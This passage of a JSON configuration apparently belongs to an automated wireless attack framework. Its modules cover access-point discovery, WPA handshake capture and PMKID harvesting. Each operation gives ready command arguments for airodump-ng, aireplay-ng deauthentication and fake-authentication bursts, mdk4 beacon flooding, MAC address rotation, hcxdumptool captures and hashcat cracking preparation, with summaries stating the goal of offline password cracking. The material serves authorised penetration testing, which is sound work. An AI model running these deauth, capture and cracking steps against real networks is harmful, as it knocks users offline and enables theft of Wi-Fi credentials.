          "idempotent": true
        },
        {
          "name": "Rsn Cipher Extract",
          "label": "Rsn Cipher Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_rsn_cipher_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/cap/enc_scan-01.cap",
            "-T",
            "fields",
            "-e",
            "wlan.rsn.pcs",
            "-e",
            "wlan.rsn.akms",
            "-Y",
            "wlan.fc.type_subtype==8"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ssid List Extract",
          "label": "Ssid List Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_ssid_list_extract_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-oE",
            "[^,]+,",
            "{artifacts}/cap/enc_scan-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ie Wpa3 Sae Hunt",
          "label": "Ie Wpa3 Sae Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_ie_wpa3_sae_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "SAE|WPA3|RSN",
            "{artifacts}/cap/enc_scan-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Ssid Dedup",
          "label": "Ap Ssid Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_ap_ssid_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/cap/ssids.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Discovered Ap Count",
          "label": "Discovered Ap Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_discovered_ap_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/cap/ssids.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Inventory Build",
          "label": "Ap Inventory Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_ap_inventory_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "ap_inventory.py",
            "--in",
            "{artifacts}/cap/enc_scan-01.csv",
            "--out",
            "{artifacts}/ap_inventory.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Beacon Fingerprint Flood Probe",
          "label": "Beacon Fingerprint Flood Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_beacon_fingerprint_flood_probe_mdk4.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "mdk4",
          "args": [
            "{iface}",
            "b",
            "-f",
            "{wl:wifi/ssid-names.txt}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rescan Mac Rotate",
          "label": "Rescan Mac Rotate",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_rescan_mac_rotate_macchanger.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-r",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Inventory Artifact Verify",
          "label": "Inventory Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_inventory_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/ap_inventory.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Inventory Hash Snapshot",
          "label": "Inventory Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_inventory_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/ap_inventory.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Report Build",
          "label": "Ap Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_ap_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "ap_report.py",
            "--in",
            "{artifacts}/ap_inventory.csv",
            "--out",
            "{artifacts}/ap_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.handshake-capture",
      "phase": "wireless",
      "label": "HANDSHAKE CAPTURE",
      "summary": "Capture WPA/WPA2 four-way handshakes for offline cracking",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        },
        {
          "key": "channel",
          "type": "port",
          "required": true
        },
        {
          "key": "client",
          "type": "text",
          "required": false
        },
        {
          "key": "ssid",
          "type": "text",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Targeted Handshake Listen",
          "label": "Targeted Handshake Listen",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_targeted_handshake_listen_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "-c",
            "{channel}",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/hs/target_hs"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Directed Deauth Burst",
          "label": "Directed Deauth Burst",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_directed_deauth_burst_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--deauth",
            "5",
            "-a",
            "{bssid}",
            "-c",
            "{client}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Broadcast Deauth Nudge",
          "label": "Broadcast Deauth Nudge",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_broadcast_deauth_nudge_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--deauth",
            "1",
            "-a",
            "{bssid}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Disassoc Variant",
          "label": "Disassoc Variant",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_disassoc_variant_aireplay_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aireplay-ng",
          "args": [
            "--fakeauth",
            "0",
            "-e",
            "{ssid}",
            "-a",
            "{bssid}",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hcx Targeted Dump",
          "label": "Hcx Targeted Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hcx_targeted_dump_hcxdumptool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hcxdumptool",
          "args": [
            "-i",
            "{iface}",
            "-w",
            "{artifacts}/hs/target.pcapng",
            "--rds=1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hcx Passive Band Dump",
          "label": "Hcx Passive Band Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hcx_passive_band_dump_hcxdumptool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hcxdumptool",
          "args": [
            "-i",
            "{iface}",
            "-w",
            "{artifacts}/hs/passive.pcapng",
            "--rds=1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Eapol Frame Filter",
          "label": "Eapol Frame Filter",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_eapol_frame_filter_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/hs/target_hs-01.cap",
            "-Y",
            "eapol",
            "-T",
            "fields",
            "-e",
            "wlan.sa",
            "-e",
            "eapol.type"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Convert To 22000 Hash",
          "label": "Convert To 22000 Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_convert_to_22000_hash_hcxpcapngtool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hcxpcapngtool",
          "args": [
            "-o",
            "{artifacts}/hs/hash.22000",
            "{artifacts}/hs/target.pcapng"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Handshake Present Verify",
          "label": "Handshake Present Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_handshake_present_verify_aircrack_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "-b",
            "{bssid}",
            "{artifacts}/hs/target_hs-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Essid Confirm In Cap",
          "label": "Essid Confirm In Cap",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_essid_confirm_in_cap_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-E",
            "{ssid}",
            "{artifacts}/hs/target_hs-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Handshake File Verify",
          "label": "Handshake File Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_handshake_file_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/hs/target_hs-01.cap",
            "{artifacts}/hs/hash.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hash Line Count",
          "label": "Hash Line Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hash_line_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/hs/hash.22000"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Handshake Hash Snapshot",
          "label": "Handshake Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_handshake_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/hs/target_hs-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hcx Potfile Review",
          "label": "Hcx Potfile Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hcx_potfile_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/hs/potfile.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Handshake Report Build",
          "label": "Handshake Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_handshake_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "hs_report.py",
            "--in",
            "{artifacts}/hs/",
            "--bssid",
            "{bssid}",
            "--out",
            "{artifacts}/hs_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hash Sanity Mode Check",
          "label": "Hash Sanity Mode Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hash_sanity_mode_check_hashcat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "hashcat",
          "args": [
            "-m",
            "22000",
            "-a",
            "0",
            "{artifacts}/hs/hash.22000",
            "--show"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hs File Dedup Sort",
          "label": "Hs File Dedup Sort",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_hs_file_dedup_sort_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/hs/handshakes.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Directed Beacon Ping",
          "label": "Client Directed Beacon Ping",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_handshake_capture_client_directed_beacon_ping_mdk4.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "client",
              "type": "text",
              "required": false,
              "default": "",
              "help": "client"
            },
            {
              "key": "ssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "ssid"
            }
          ],
          "runner": "script",
          "binary": "mdk4",
          "args": [
            "{iface}",
            "x",
            "-c",
            "{channel}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.pmkid-attack",
      "phase": "wireless",
      "label": "PMKID ATTACK",
      "summary": "Clientless PMKID harvesting and offline cracking",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": false,
          "default": ""
        }
      ],
      "operations": [
        {
          "name": "Pmkid Target Dump",
          "label": "Pmkid Target Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_target_dump_hcxdumptool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hcxdumptool",
          "args": [
            "-i",
            "{iface}",
            "-w",
            "{artifacts}/pmkid/target.pcapng",
            "--rds=1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmkid Broadcast Sweep",
          "label": "Pmkid Broadcast Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_pmkid_broadcast_sweep_hcxdumptool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hcxdumptool",
          "args": [
            "-i",
            "{iface}",
            "-w",
            "{artifacts}/pmkid/sweep.pcapng",
            "--rds=1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Extract 22000 Pmkid",
          "label": "Extract 22000 Pmkid",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_extract_22000_pmkid_hcxpcapngtool.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hcxpcapngtool",
          "args": [
            "-o",
            "{artifacts}/pmkid.22000",
            "{artifacts}/pmkid/target.pcapng"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Extract 16800 Legacy",
          "label": "Extract 16800 Legacy",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_pmkid_attack_extract_16800_legacy_hcxpcapngtool.txt",
          "inputs": [
